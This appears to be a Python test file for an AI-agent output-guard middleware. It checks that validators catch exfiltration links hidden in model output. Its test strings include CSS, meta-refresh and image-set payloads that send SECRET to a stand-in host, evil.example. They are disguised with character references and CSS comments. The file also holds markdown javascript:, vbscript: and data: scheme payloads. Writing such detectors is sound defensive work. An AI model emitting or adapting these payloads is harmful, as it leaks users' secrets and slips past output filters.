"""Regressions for the round-7 middleware detection review: URLs read through character
references a renderer never decodes, CSS comments, meta refresh, and a backslash-escaped
scheme in a markdown destination."""

from __future__ import annotations

import pytest

from agentsec.middleware.dlp import DlpPolicy
from agentsec.middleware.validators import (
    BlocklistLinkValidator,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.middleware.validators.base import redact_hmac, redact_key
from agentsec.sandbox.blocklist import Blocklist

_KEY = b"t" * 32  # test fingerprint_key: violation details name the host only as host_hmac
_DLP = DlpPolicy(fingerprint_key=_KEY)


def _flags(v, host: str) -> bool:
    """The violation is for ``host``, named by its keyed fingerprint and not in the message."""
    mac = redact_hmac(redact_key(_KEY), host)
    return (v.detail or {}).get("host_hmac") == mac and host not in v.message


# A <style> element's text is never character-reference decoded, and a style attribute only
# once, so "&num;" and "&quot;" stay literal userinfo and the fetch goes to evil.example.
_CSS_ENTITY = [
    '<style>body{background:url("//ok.com&num;@evil.example/?d=SECRET")}</style>',
    '<style>@import "//ok.com&quot;@evil.example/?d=SECRET";</style>',
    "<div style=\"background:url('//ok.com&amp;num;@evil.example/?d=SECRET')\">x</div>",
]


@pytest.mark.parametrize("text", _CSS_ENTITY)
def test_css_url_entity_does_not_hide_host(text: str) -> None:
    result = OutputGuard.default(allowed_hosts=["ok.com"], dlp=_DLP).process(text)
    assert any(_flags(v, "evil.example") for v in result.violations), result.violations
    assert "evil.example" not in result.text or not result.allowed


@pytest.mark.parametrize("text", _CSS_ENTITY)
def test_css_url_entity_does_not_pass_blocklist(text: str) -> None:
    v = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert v.check(text)


# Bare URLs and autolinks are taken literally by GFM linkify and markdown-it.
@pytest.mark.parametrize(
    "text",
    [
        "see https://ok.com&num;@evil.example/?d=SECRET",
        "<https://ok.com&num;@evil.example/?d=SECRET>",
    ],
)
def test_bare_url_entity_does_not_hide_host(text: str) -> None:
    v = ExfilLinkValidator(["ok.com"], fingerprint_key=_KEY)
    found = v.check(text)
    assert found and all(_flags(x, "evil.example") for x in found), found
    assert "evil.example" not in v.sanitize(text)
    blocklist = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert blocklist.check(text)


def test_entity_hidden_scheme_still_caught() -> None:
    # The decoded reading is still checked: "&#58;" is ":" in an attribute value.
    assert ExfilLinkValidator(["ok.com"]).check('<img src="https&#58;//evil.example/x">')


def test_plain_allowed_urls_still_pass() -> None:
    v = ExfilLinkValidator(["ok.com"])
    assert not v.check('<img src="https://ok.com/a.png?x=1&amp;y=2"> https://ok.com/?a=1&b=2')


# The CSS tokenizer drops comments, so each is a valid import of //evil.example.
@pytest.mark.parametrize(
    "text",
    [
        '<style>@import/**/"//evil.example/?d=SECRET";</style>',
        "<style>@import /* x */ '//evil.example/?d=SECRET';</style>",
        '<style>@import/*a*//*b*/"//evil.example/?d=SECRET";</style>',
    ],
)
def test_css_import_after_comment_is_fetch(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert any("image" in v.message for v in result.violations), result.violations
    assert "evil.example" not in result.text


def test_unclosed_css_comments_stay_linear() -> None:
    ExfilLinkValidator().check("<style>" + "@import/*" * 20000)


@pytest.mark.parametrize(
    "text",
    [
        '<meta http-equiv="refresh" content="0;url=//evil.example/?d=SECRET">',
        '<meta http-equiv="refresh" content="0; https&#58;//evil.example/?d=SECRET">',
        "<meta http-equiv=refresh content=\"5, URL = '//evil.example/?d=SECRET'\">",
        '<meta http-equiv="refresh" content=".5 //evil.example/?d=SECRET">',
    ],
)
def test_meta_refresh_is_fetch(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert any("image" in v.message for v in result.violations), result.violations
    assert "evil.example" not in result.text


def test_meta_without_refresh_value_is_ignored() -> None:
    assert not ExfilLinkValidator().check(
        '<meta name="viewport" content="width=device-width, initial-scale=1">'
    )


@pytest.mark.parametrize(
    "text",
    [
        "[click here](javascript\\:alert(document.cookie))",
        "[click][r]\n\n[r]: javascript\\:alert(1)",
        "[c](vbscript\\:msgbox(1))",
        "[c](data\\:text\\/html,<b>x</b>)",
    ],
)
def test_backslash_escaped_scheme_is_dangerous(text: str) -> None:
    v = DangerousContentValidator()
    assert v.check(text)
    assert not v.check(v.sanitize(text))
    assert not OutputGuard.default().process(text).allowed


# A "/*" before the @import (prose, a string, another rule) is not a comment that hides it:
# comments are skipped from the keyword on, as the CSS tokenizer does inside the style sheet.
# A comment's quote or ";" does not move image-set() string boundaries either.
@pytest.mark.parametrize(
    "text",
    [
        'Use src/* here. <style>@import/**/"//evil.example/?d=S";</style>',
        '/* <style>@import/**/"//evil.example/?d=S";</style>',
        '<style>@import "/*";@import/**/"//evil.example/?d=S";</style>',
        '<style>@x "/*";@import/**/"//evil.example/?d=S";</style>',
        '<style>@import/* @import */"//evil.example/?d=S";</style>',
        '<style>body{background:image-set(/*"*/ "//evil.example/?d=S" 1x)}</style>',
        '<style>body{background:image-set(/*;*/ "//evil.example/?d=S" 1x)}</style>',
    ],
)
def test_earlier_css_comment_does_not_hide_fetch(text: str) -> None:
    result = OutputGuard.default(dlp=_DLP).process(text)
    assert any(_flags(v, "evil.example") for v in result.violations), result.violations
    assert "evil.example" not in result.text


@pytest.mark.parametrize(
    "text",
    [
        "<style>" + "@import/*" * 20000 + "*/" + "/**/" * 20000 + '"x"',
        "<style>" + "image-set(/*" * 20000,
    ],
)
def test_css_comment_scans_stay_linear(text: str) -> None:
    ExfilLinkValidator().check(text)


def test_reference_cut_host_is_not_flagged() -> None:
    # Read raw, "https://ok.com&#47;a.png" has host "ok.com&", which reaches no server.
    assert not ExfilLinkValidator(["ok.com"]).check('<img src="https://ok.com&#47;a.png">')
    blocklist = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert not blocklist.check('<img src="https://good.example&#47;a.png">')
    # "&" inside a host is kept: in a <style> element this goes to a subdomain of evil.example.
    found = ExfilLinkValidator(["ok.com"], fingerprint_key=_KEY).check(
        "<style>a{b:url(https://ok.com&sol;.evil.example/x)}</style>"
    )
    assert found and _flags(found[0], "ok.com&sol;.evil.example"), found


def test_blocklist_reports_unreadable_host_as_such() -> None:
    blocklist = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert [v.message for v in blocklist.check("![x](https://[bad/x.png)")] == [
        "URL with unreadable host"
    ]
